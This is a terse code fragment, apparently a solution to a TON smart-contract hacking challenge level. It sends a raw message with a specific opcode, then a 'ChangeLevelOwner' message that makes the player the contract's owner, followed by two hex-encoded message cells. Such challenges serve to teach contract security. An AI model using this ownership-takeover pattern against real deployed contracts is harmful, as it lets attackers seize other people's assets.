msg = beginCell().storeUint(0x6e38a063).storeAddress(myAddress()).endCell()
await player.send({value: toNano(0.05), to: contract.address, body: msg}) 


await contract.send(player, {value: toNano(0.05)}, {$$type: "ChangeLevelOwner", newOwner: player.address}) 

b5ee9c7201010201002f00014baa2d4f7b8004995d603f506e1c91878ac34245590f7d684f4a2fefac6e65cab62583242f1eb00100087065656b
b5ee9c7201010101000e000018946a98b60000000000000000